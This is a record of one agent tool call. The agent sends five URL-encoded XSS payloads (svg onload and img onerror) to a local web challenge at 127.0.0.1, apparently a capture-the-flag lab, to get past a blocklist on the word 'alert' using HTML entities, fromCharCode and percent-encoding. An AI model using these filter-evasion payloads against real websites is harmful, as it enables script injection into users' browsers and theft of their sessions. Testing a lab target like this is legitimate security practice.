# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, 若全部仍回 Failed! 则改用 use_browser 验证 HTML 实体解码路径","directly_call_identifier":"bypass_alert_filter_variants","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"base-url":"http://127.0.0.1:32863","concurrent":1,"https":"no","max-body-size":4096,"method":"GET","paths":"\u003c|TOOL_PARAM_paths_[current-nonce]|\u003e\n/page?name=%3Csvg%20onload%3Dal%26%23101%3Bert%28%27XSS%27%29%3E\n/page?name=%3Csvg%20onload%3Dwindow%5B%27al%26%23101%3Bert%27%5D%28%27XSS%27%29%3E\n/page?name=%3Csvg%20onload%3Dwindow%5BString.fromCharCode%2897%2C108%2C101%2C114%2C116%29%5D%28%27XSS%27%29%3E\n/page?name=%3Cimg%20src%3Dx%20onerror%3D%61ler%74%28%27XSS%27%29%3E\n/page?name=%3Csvg%20onload%3D%26%2397%3Bl%26%23101%3Brt%28%27XSS%27%29%3E\n\u003c|TOOL_PARAM_paths_END_[current-nonce]|\u003e","redirect-times":3,"timeout":10},"next_movements":[{"content":"批量测试绕过 alert 黑名单的变体（HTML 实体解码 / fromCharCode），筛选服务端不再返回 Failed! 的 payload","id":"test_payloads_browser","op":"doing"}],"server_name":""}
```

